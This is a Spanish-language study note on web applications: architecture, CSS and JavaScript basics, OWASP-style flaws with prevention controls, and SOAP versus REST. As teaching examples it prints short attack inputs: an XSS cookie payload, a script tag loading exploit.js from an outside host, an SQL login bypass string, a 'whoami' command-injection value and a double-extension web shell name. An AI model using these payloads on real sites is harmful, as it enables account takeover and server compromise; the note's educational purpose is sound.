---
tags:
  - web
  - aplicaciones-web
  - ciberseguridad
  - owasp
  - frontend
  - backend
aliases:
  - Web Application
  - Estructura de aplicaciones web
  - Vulnerabilidades web
  - OWASP Top 10
---

# Aplicaciones Web: Estructura y Seguridad

> [!abstract] Resumen
> Una **aplicación web** es un sitio dinámico y funcional que se ejecuta de forma remota en un servidor y se consume desde el navegador. Está siempre expuesta a cualquiera con acceso a Internet, por lo que su diseño (infraestructura, componentes, arquitectura) y su desarrollo deben seguir buenas prácticas de seguridad para evitar vulnerabilidades que afecten tanto al cliente como al servidor.

## Índice

- [[#Aplicaciones web vs. aplicaciones nativas del SO]]
- [[#Seguridad en aplicaciones web]]
- [[#Vulnerabilidades: impacto en el mundo real]]
- [[#Estructura de una aplicación web]]
- [[#Tecnologías del front-end]]
- [[#Vulnerabilidades web explicadas]]
- [[#Estándares de API: SOAP vs. REST]]

---

## Aplicaciones web vs. aplicaciones nativas del SO

### Ventajas de las aplicaciones web

- **Independientes de la plataforma:** corren en el navegador de cualquier sistema operativo, sin instalación ni consumo de espacio en disco, porque su funcionalidad se ejecuta de forma remota en el servidor.
- **Unidad de versión:** todos los usuarios usan la misma versión, actualizable en un único lugar (el servidor web), sin distribuir actualizaciones a cada usuario. Esto reduce costos de mantenimiento y soporte.

### Ventajas de las aplicaciones nativas

- **Velocidad:** al usar las bibliotecas nativas del sistema operativo, cargan e interactúan más rápido.
- **Mayor capacidad:** tienen integración más profunda con el SO y no están limitadas a las capacidades del navegador.

> [!note] Reconstrucción de esta sección
> En el archivo original, el texto de esta comparación llegó **mezclado y cortado a la mitad** (frases de "ventajas nativas" entrelazadas con las de "sitios web estáticos"). Lo reordené como arriba; el contenido es el mismo, solo corregí el orden.

---

## Seguridad en aplicaciones web

Las aplicaciones web están en **constante riesgo**, al estar disponibles para cualquiera con acceso a Internet. Por eso se deben aplicar buenas prácticas durante su desarrollo y lanzamiento, como:

- Pruebas de **pentesting**.
- Seguir la **guía de pruebas de seguridad web de OWASP**.
- Revisar tanto el **backend** como el **frontend**, llevando un control de esto durante todo el desarrollo del proyecto.

No supervisar el desarrollo ni aplicar buenas prácticas puede dejar la aplicación con demasiadas vulnerabilidades, afectando tanto a los **clientes** como al **servidor**, ya que distintos ataques pueden comprometer tanto el backend como el frontend.

---

## Vulnerabilidades: impacto en el mundo real

| Falla | Escenario del mundo real |
| --- | --- |
| **Inyección SQL** | Obtener nombres de usuario de Active Directory y realizar un ataque de pulverización de contraseñas (*password spraying*) contra una VPN o un portal de correo electrónico |
| **Inclusión de archivos** | Leer el código fuente para encontrar una página o directorio oculto que exponga funcionalidad adicional, utilizable para obtener ejecución remota de código |
| **Subida de archivos sin restricciones** | Una aplicación que permite subir una foto de perfil, pero no valida el tipo de archivo, puede aprovecharse para obtener control total del servidor subiendo código malicioso |
| **Referencia insegura a objetos directos (IDOR)** | Combinada con una falla de control de acceso, a menudo permite acceder a archivos o funcionalidades de otro usuario. Por ejemplo, al editar el perfil propio en `/user/701/edit-profile`, cambiar el `701` por `702` podría permitir editar el perfil de otro usuario |
| **Control de acceso roto** | Si el registro de cuentas está mal diseñado, un usuario puede escalar privilegios al registrarse. Por ejemplo, si la solicitud `POST` de registro envía `username=bjones&password=Welcome1&email=bjones@inlanefreight.local&roleid=3`, manipular el parámetro `roleid` a `0` o `1` podría permitir registrar directamente un usuario **administrador** |

---

## Estructura de una aplicación web

La estructura de una aplicación web consta de varias capas, que se resumen en tres categorías: **infraestructura**, **componentes** y **arquitectura**.

### Infraestructura

Se pueden usar distintos tipos de configuración, entre ellos:

- **Cliente – servidor**
- **Un solo servidor**
- **Varios servidores – una sola base de datos**
- **Varios servidores – varias bases de datos**

Cada configuración sirve para casos distintos, y cada empresa elige la suya según sus necesidades. Algunas buscan que, si se ataca un servidor, esto no afecte tanto al resto de la infraestructura ni a la base de datos.

### Componentes

1. **Cliente**
2. **Servidor**
   - Servidor web
   - Lógica de aplicación
   - Base de datos
3. **Servicios**
   - Integración de terceros
   - Integración de aplicaciones web
4. **Funciones**

### Arquitectura

Se organiza en tres capas:

| Capa | Descripción |
| --- | --- |
| **Capa de Presentación** | Componentes de la interfaz de usuario que permiten la comunicación con la aplicación y el sistema. El cliente accede a través del navegador, y se devuelven en forma de HTML, JavaScript y CSS |
| **Capa de Aplicación** | Garantiza que todas las solicitudes del cliente se procesen correctamente. Verifica criterios como autorización, privilegios y los datos que se pasan al cliente |
| **Capa de Datos** | Trabaja en estrecha colaboración con la capa de aplicación para determinar dónde se almacenan y cómo se accede a los datos necesarios |

---

## Tecnologías del front-end

### CSS (Cascading Style Sheets)

**CSS** es un lenguaje de hojas de estilo que controla la **apariencia visual** de una página web. Mientras que HTML aporta la estructura y el contenido (encabezados, párrafos, imágenes), CSS aporta el estilo (colores, tipografías, disposición), separando el **contenido** de la **presentación**.

**Sintaxis básica.** CSS funciona seleccionando un elemento HTML y aplicándole reglas de estilo:

```
selector { propiedad: valor; }
```

- **Selector:** el elemento HTML a estilizar (p. ej. `h1`, `p`, o una clase/ID específica).
- **Propiedad:** la característica visual a cambiar (p. ej. `background-color`, `font-size`).
- **Valor:** el ajuste a aplicar (p. ej. `black`, `10px`).

**Ejemplo:** este código pone el fondo de toda la página en negro y el encabezado principal en blanco y centrado:

```css
body {
  background-color: black;
}

h1 {
  color: white;
  text-align: center;
}
```

**Capacidades avanzadas y frameworks.** CSS no se limita a colores y tipografías básicas; también permite tareas complejas como:

- **Animaciones:** objetos en movimiento o efectos 3D avanzados.
- **Estilos dinámicos:** combinados con JavaScript, para cambiar estilos según las acciones del usuario (movimiento del ratón, teclas pulsadas).

Como escribir CSS para cada elemento puede ser muy laborioso, los desarrolladores suelen usar **frameworks de CSS**: colecciones de estilos ya escritos (como Bootstrap, Bulma o SASS) que agilizan la construcción de aplicaciones web modernas y visualmente atractivas.

### JavaScript

**JavaScript** es un lenguaje de programación que aporta **interactividad y funcionalidad** a las páginas web. Mientras HTML estructura el contenido y CSS lo estiliza, JavaScript hace que la página sea **dinámica** y reaccione a las acciones del usuario. Sin JavaScript, una página web sería en su mayoría estática.

**Cómo se implementa.** El código de JavaScript lo ejecuta un **motor de JavaScript** integrado en todo navegador moderno. Esto se conoce como ejecución del lado del **cliente** (*client-side*), porque ocurre en la máquina del usuario, no en el servidor web. Existen dos formas principales de incluir JavaScript en una página:

- **Inline (incrustado):** el código va directamente dentro de etiquetas `<script>` en el archivo HTML.

  ```html
  <script type="text/javascript">
    // Código JavaScript aquí
  </script>
  ```

- **Externo:** enlazando a un archivo `.js` aparte, lo cual favorece la organización del código.

  ```html
  <script src="./script.js"></script>
  ```

**Para qué se usa.** JavaScript controla el comportamiento de la página:

- **Manipular HTML:** cambiar texto, imágenes u otros elementos de forma dinámica, sin recargar la página. Ejemplo:

  ```javascript
  document.getElementById("button1").innerHTML = "¡Texto cambiado!";
  ```

- **Interacción con el usuario:** gestionar eventos como clics de botones, envíos de formularios y movimientos del ratón.
- **Solicitudes asíncronas (Ajax):** comunicarse con el servidor web en segundo plano para enviar o recuperar datos, lo que permite que partes de una página (como un *feed* de redes sociales) se actualicen en tiempo real.
- **Animaciones:** efectos visuales complejos que CSS por sí solo no permite.

**Frameworks de JavaScript.** Para acelerar el desarrollo, se suelen usar colecciones de código y librerías ya escritas, que simplifican tareas complejas (como implementar un login o actualizaciones dinámicas) sin construir todo desde cero. Algunos de los más comunes:

- **Angular**
- **React**
- **Vue**
- **jQuery**

> [!tip] Revisar el código fuente
> Otro aspecto importante en el desarrollo de una aplicación web es revisar el **código fuente**, ya que con las **DevTools** del navegador se puede ver ese código. Si hubiera algo comprometedor expuesto ahí (credenciales, lógica sensible, comentarios con información interna), quedaría disponible para un posible atacante.

---

## Vulnerabilidades web explicadas

### Inyección HTML (HTML Injection)

Ocurre cuando una entrada del usuario **sin filtrar** se muestra directamente en una página web. Un atacante puede enviar código HTML malicioso, que el navegador renderizará como parte del contenido de la página.

- **Causa raíz:** la aplicación no valida ni sanitiza la entrada del usuario antes de renderizarla, tanto en el **front-end** (con JavaScript) como en el **back-end** (en el servidor).
- **Uso práctico:** desfigurar una página (cambiando su apariencia), insertar formularios de inicio de sesión falsos para robar credenciales, o mostrar publicidad maliciosa. Por ejemplo, inyectar una etiqueta `<style>` puede cambiar el fondo de la página.

> [!warning] Alcance del ataque
> El ejemplo típico es un ataque del lado del **cliente**: los cambios son temporales y solo afectan a quien introdujo la entrada; al recargar la página, se revierte. Sin embargo, si esa entrada se **almacena** en el servidor (como un comentario de usuario), el ataque puede volverse **persistente** y afectar a todos los visitantes.

### Cross-Site Scripting (XSS)

Ataque que se construye sobre la inyección HTML, pero inyectando código **JavaScript** malicioso en lugar de solo HTML, con el objetivo de ejecutar código dentro del navegador de la víctima para ataques más avanzados.

**Tipos de XSS:**

| Tipo | Descripción |
| --- | --- |
| **Reflejado (Reflected)** | La entrada del usuario se muestra de vuelta de forma inmediata |
| **Almacenado (Stored)** | La entrada maliciosa se guarda y se muestra a otros usuarios más adelante |
| **Basado en DOM (DOM XSS)** | La entrada del usuario se escribe directamente en el DOM de la página |

**Uso práctico.** Un atacante puede aprovechar XSS para robar información sensible, como la **cookie de sesión** del usuario. Por ejemplo, con la carga útil:

```html
#"><img src=/ onerror=alert(document.cookie)>
```

Se ejecuta código que accede al objeto `document.cookie` y lo muestra, lo que podría usarse para **secuestrar la sesión** de la víctima.

- **Causa raíz:** la misma que en la inyección HTML: la aplicación no sanitiza correctamente la entrada del usuario antes de mostrarla en la página.

### Cross-Site Request Forgery (CSRF)

Ataque que obliga a un usuario **autenticado** a enviar, sin saberlo, una solicitud maliciosa a una aplicación web en la que tiene sesión iniciada. El atacante construye la solicitud, pero es el **navegador de la víctima** quien la ejecuta, usando sus propias cookies de sesión y privilegios.

**Ejemplo:** si el usuario tiene sesión iniciada en su banca en línea, un atacante puede engañarlo para que haga clic en un enlace que, de forma oculta, incluye una solicitud para transferir dinero de su cuenta a la del atacante. Como el usuario ya está autenticado, su navegador envía la cookie de sesión junto con la solicitud maliciosa, y el servidor del banco la procesa como si el propio usuario la hubiera hecho.

**Cómo se ejecuta.** Los ataques CSRF suelen apoyarse en otras vulnerabilidades, como **inyección HTML** o **XSS**. Por ejemplo, un atacante podría publicar un comentario en un sitio vulnerable con una carga útil de JavaScript maliciosa:

```html
"><script src=//www.example.com/exploit.js></script>
```

Cuando un usuario con sesión iniciada (por ejemplo, un administrador) ve ese comentario, su navegador ejecuta automáticamente `exploit.js`. Ese script podría, por ejemplo, cambiar la contraseña de su cuenta por una conocida por el atacante. El servidor ve una solicitud de cambio de contraseña válida proveniente de un usuario autenticado, y la procesa.

**Métodos de prevención:**

| Control | Descripción |
| --- | --- |
| **Sanitización** | Eliminar caracteres potencialmente peligrosos (como `<` o `>`) de la entrada del usuario y de los datos antes de mostrarlos en una página |
| **Validación** | Asegurar que los datos enviados por el usuario tengan el formato esperado (p. ej., que un correo tenga forma de `usuario@ejemplo.com`) |
| **Tokens anti-CSRF** | Defensa principal. El servidor genera un token único e impredecible por sesión o por solicitud, que debe incluirse en cualquier solicitud que cambie el estado del sistema. El servidor lo valida antes de procesar la solicitud, frustrando a quien no pueda adivinarlo |
| **Cookies SameSite** | Defensa a nivel navegador: el atributo `SameSite=Strict` o `SameSite=Lax` le indica al navegador que no envíe la cookie en solicitudes de origen cruzado, que es como se inician la mayoría de los ataques CSRF |

> [!danger] Por qué es peligroso
> CSRF es peligroso porque secuestra la sesión **autenticada** de un usuario para realizar acciones sin su consentimiento. La defensa adecuada consiste en validar que toda solicitud que cambie el estado del sistema sea intencional y provenga de la propia aplicación, no de un sitio externo.

### Autenticación y control de acceso rotos

Esta categoría cubre dos fallas relacionadas:

- **Autenticación rota (Broken Authentication):** vulnerabilidades que permiten evadir los mecanismos de inicio de sesión, por ejemplo, iniciando sesión sin contraseña o escalando privilegios hasta administrador.
- **Control de acceso roto (Broken Access Control):** fallas que permiten a un usuario acceder a páginas o realizar acciones para las que no está autorizado, como un usuario normal accediendo a un panel exclusivo de administrador.

Estas vulnerabilidades socavan directamente la seguridad y la confianza de la aplicación, y pueden derivar en el **control total** de una cuenta o del sistema.

**Ejemplo.** Un *bypass* de autenticación sencillo se logra ingresando `' or 0=0 #` en un campo de usuario o correo, lo que engaña a la base de datos para que devuelva siempre un resultado "verdadero" e inicie sesión al atacante.

### Subida de archivos maliciosos

Existe cuando una aplicación web permite a los usuarios subir archivos pero no los valida correctamente. Un atacante puede subir un script malicioso (como un archivo PHP) en lugar del tipo de archivo esperado (como una imagen JPG).

Una vez que el script malicioso está en el servidor, el atacante puede ejecutar comandos, pudiendo obtener el control total del servidor web.

**Ejemplo.** Un atacante puede evadir una validación débil subiendo un archivo con **doble extensión**, como `shell.php.jpg`. El sistema puede verificar solo la extensión final (`.jpg`) y permitir la subida, pero el servidor podría ejecutarlo igualmente como un script PHP.

### Inyección de comandos (Command Injection)

Ocurre cuando una aplicación toma la entrada del usuario y la usa para construir un comando que ejecuta el sistema operativo del servidor. Si esa entrada no se sanitiza, un atacante puede inyectar sus propios comandos.

Permite ejecutar comandos directamente en el servidor *back-end*, lo que supone una vía directa para comprometer todo el sistema.

**Ejemplo.** Si una aplicación usa una dirección IP proporcionada por el usuario en un comando como `ping [IP_ADDRESS]`, un atacante podría enviar `8.8.8.8 | whoami`. El servidor haría ping a la IP y luego ejecutaría el comando `whoami`.

### Inyección SQL (SQLi)

Similar a la inyección de comandos: ocurre cuando una aplicación usa entrada del usuario sin sanitizar para construir una consulta a la base de datos. Un atacante puede inyectar código SQL malicioso para manipular la lógica de la consulta.

Permite evadir la autenticación, robar, modificar o eliminar datos de la base de datos, y en algunos casos incluso ejecutar comandos en el propio servidor de base de datos.

**Ejemplo.** En una consulta de búsqueda de usuarios como `select * from users where name like '%$searchInput%'`, un atacante podría alterar la búsqueda para volcar el contenido de la base de datos o evadir un inicio de sesión.

> [!note] Más detalle sobre SQLi
> Esta sección solo resume la idea general. Para la explicación completa, con ejemplos de ataques `UNION` y de inyección SQL ciega, consulta [[Inyección SQL]], [[Ataques UNION (SQLi)]] e [[Inyección SQL Ciega (Blind)]].

---

## Estándares de API: SOAP vs. REST

**SOAP** y **REST** son dos estándares o estilos arquitectónicos comunes para construir APIs. Definen las reglas de cómo deben estructurarse las solicitudes y respuestas de la API.

| | SOAP (Simple Object Access Protocol) | REST (Representational State Transfer) |
| --- | --- | --- |
| **Naturaleza** | Estándar estricto, basado en protocolo | Estilo arquitectónico más flexible y ligero |
| **Formato** | Usa **XML** para todos los mensajes | Usa la **ruta de la URL** para identificar recursos (p. ej. `/users/123`) |
| **Uso típico** | Muy útil para transferir datos altamente estructurados o complejos | — |
